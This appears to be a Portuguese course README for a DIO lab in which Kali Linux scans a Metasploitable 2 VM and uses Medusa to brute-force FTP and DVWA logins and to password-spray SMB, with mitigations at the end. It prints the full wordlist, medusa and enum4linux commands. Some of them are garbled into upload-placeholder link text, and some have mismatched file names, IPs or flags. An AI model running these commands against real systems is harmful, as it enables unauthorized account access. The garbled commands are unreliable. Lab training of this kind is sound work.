[3 Kali Linux  Conexão ao serviço FTP.txt](https://github.com/user-attachments/files/35562200/3.Kali.Linux.Conexao.ao.servico.FTP.txt)[2 Kali Linux Medusa e autenticação FTP.txt](https://github.com/user-attachments/files/35562198/2.Kali.Linux.Medusa.e.autenticacao.FTP.txt)[1 Kali Linux  Criação das listas.txt](https://github.com/user-attachments/files/35562195/1.Kali.Linux.Criacao.das.listas.txt)[3 Kali Linux  Criação das listas SMB.txt](https://github.com/user-attachments/files/35562169/3.Kali.Linux.Criacao.das.listas.SMB.txt)[2 Kali Linux  Abri o serviço.txt](https://github.com/user-attachments/files/35562168/2.Kali.Linux.Abri.o.servico.txt)[1 Kali Linux  Conexão ao serviço.txt](https://github.com/user-attachments/files/35562167/1.Kali.Linux.Conexao.ao.servico.txt)[1 Kali Linux  Conexão ao serviço.txt](https://github.com/user-attachments/files/35562140/1.Kali.Linux.Conexao.ao.servico.txt)[2 Kali Linux Medusa descobri senha fromulario weg.txt](https://github.com/user-attachments/files/35562132/2.Kali.Linux.Medusa.descobri.senha.fromulario.weg.txt)[1 Kali Linux  Criação das listas.txt](https://github.com/user-attachments/files/35562129/1.Kali.Linux.Criacao.das.listas.txt)[1 Kali Linux  Teste de conectividade.txt](https://github.com/user-attachments/files/35562103/1.Kali.Linux.Teste.de.conectividade.txt)# DIOcybersecurity
# DIO | Módulo 4 — Segurança de login no Kali Linux

Aprenda a verificar a conexão com uma máquina de laboratório, identificar serviços e reconhecer tentativas de login aceitas e recusadas em FTP, DVWA e SMB.

## Antes de começar

1. No VirtualBox, ligue o **Kali Linux** e o **Metasploitable 2**. Conecte as duas máquinas virtuais à mesma rede **Somente hospedeiro (Host-only)**. Mantenha o Metasploitable 2 apenas nessa rede.
2. Na tela do **Metasploitable 2**, abra o terminal e digite `ip addr`. Procure o endereço IPv4 da interface de rede. Ignore `127.0.0.1`.
3. Abra o terminal do **Kali Linux**. Os exemplos usam `192.168.56.102`. Troque esse endereço pelo IP que você encontrou. Se o DVWA estiver em outra VM, abra o endereço dessa VM no navegador.

## 1. Testar a conexão

```bash
ping -c 3 192.168.56.102
```

O Kali envia três solicitações. Se aparecer `3 received`, recebeu três respostas. Se aparecer `0 received`, confira o IP e se as duas VMs estão ligadas e na mesma rede.

## 2. Ver quais serviços estão disponíveis

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.102
```

Procure `open` na saída. Isso indica que há um serviço aceitando conexões naquela porta. A coluna `SERVICE` identifica o serviço, quando possível. Neste laboratório, as portas de interesse são 21 (FTP), 22 (SSH), 80 (web) e 139 ou 445 (SMB).

## 3. Testar o login FTP

```bash
ftp 192.168.56.102
```

Quando o programa pedir, digite o usuário e a senha da conta de teste fornecida no laboratório. Compare uma tentativa com senha errada e outra com a senha correta.

| Resposta | O que significa |
|---|---|
| `220` | O servidor respondeu e está pronto para receber o login. |
| `530` | O login foi recusado neste teste. |
| `230` | O login foi aceito. |

Digite `quit` para fechar a sessão.

Código 1: Kali Linux  Conectividade e verificação de serviços

[Uploadping -c 3 192.168.56.102ing 1 Kali Linux  Teste de conectividade.txt…]()

[Uploading 2 Kali Linux  Identinmap -sV -p 21,22,80,445,139 192.168.56.192ficação de serviços com Nmap.txt…]()

[Uploading 3 Kali Linux  Coftp 192.168.56.192nexão ao serviço FTP.txt…]()


Código 2 :  Kali Linux  Conectividade e descobrir senha de acesso

[Uecho -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txtploading 1 Kali Linux  Criação das listas.txt…]()

[medusa -h 192.168.56.192 -u user.txt -p  pass.txt -m ftp -t 6Uploading 2 Kali Linux Medusa e autenticação FTP.txt…]()

[Upftp 192.168.56.192loading 3 Kali Linux  Conexão ao serviço FTP.txt…]()


## 4. Testar o login web no DVWA

1. No navegador do Kali, abra a página do DVWA indicada no seu laboratório.
2. Faça um login com a conta de teste e uma senha errada. Anote a mensagem e o horário.
3. Repita com a senha correta. Verifique se você entrou na área autenticada e compare com o resultado anterior.

Se houver logs de autenticação, confira os dois horários. O código HTTP `200` pode aparecer mesmo quando o login é recusado.

Código:  Kali Linux  Ataque de força bruta em formulários de login web

[Uploaecho -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "user\nmsfadmin\nadmin\nroot" > users.txtding 1 Kali Linux  Criação das listas.txt…]()

[Uploading medusa -h 192.168.56.192 -u user.txt -p  pass.txt -m http\
-m PAGE:'/dwva/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=login' \
-m 'FAIL=Login failed' -t 62 Kali Linux Medusa descobri senha fromulario weg.txt…]()


## 5. Conferir os compartilhamentos SMB

Troque `USUARIO_DE_TESTE` pelo nome da conta autorizada do laboratório.

```bash
smbclient -L //192.168.56.102 -U USUARIO_DE_TESTE
```

Digite a senha quando solicitada. Anote os nomes dos compartilhamentos listados e compare com os que a conta deveria visualizar.

Código: Kali Linux  Ataque Enumeração SMB e Password Spraying

[Uploading enum4linux -a 192.168.56.102 | tee enum4_output.txt 1 Kali Linux  Conexão ao serviço.txt…]()

[Uploadin  less enum4_output_auth.txtg 2 Kali Linux  Abri o serviço.txt…]()

[Upecho -e "user\nmsfadmin\nservice" > smb_users.txt
loading 3 Kali Linux  Criação das listas SMB.txt…]()

[4 Kali Linux  Criação das senhas SMB.txt](https://github.com/user-attachments/files/35562174/4.Kali.Linux.Criacao.das.senhas.SMB.txt)
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

medusa -h 192.168.56.102 -U smb_user.txt -P  senhas_spray.txt -M smbnt -t 2 -T 50
[5  Kali Linux Medusa.txt](https://github.com/user-attachments/files/35562177/5.Kali.Linux.Medusa.txt)

smbclient -L //192.168.56.102 -U msfadmin
[6  Kali Linux Comando SMBClient.txt](https://github.com/user-attachments/files/35562178/6.Kali.Linux.Comando.SMBClient.txt)



## O que a aula demonstra

O **Medusa** é apresentado no treinamento para ilustrar tentativas automatizadas de autenticação. Na **força bruta**, várias senhas são tentadas. No **password spraying**, uma ou poucas senhas são tentadas em várias contas.

| Serviço | Como reduzir o risco |
|---|---|
| FTP | Desativar o FTP legado quando possível e usar SFTP para transferências. |
| Web | Limitar a frequência de tentativas e monitorar falhas repetidas. |
| SMB | Restringir o acesso à rede necessária e revisar permissões de compartilhamento. |

Código: 


## Referências

- [Material do desafio DIO](https://hermes.dio.me/files/assets/2dd3d3ad-b7e5-4325-8d1d-ddd8e7205fea.pdf)
- [Manual do Nmap](https://nmap.org/book/)
- [OWASP — Autenticação](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [MITRE ATT&CK — Password Spraying](https://attack.mitre.org/techniques/T1110/003/)

## Recursos Úteis

Slide: Criando um Ataque Brute Force de senhas com Medusa e Kali Linux

## Documentações Oficiais

Kali Linux – Site Oficial
DVWA – Damn Vulnerable Web Application
Medusa – Documentação
Nmap – Manual Oficial

## Materiais Complementares sobre GitHub

GitHub Quick Start – Repositório com links para aulas de Git e GitHub
GitBook: Formação GitHub Certification – Material textual sobre GitHub
Documentação do GitHub – Guia completo para uso do GitHub
GitHub Markdown – Guia de sintaxe de Markdown
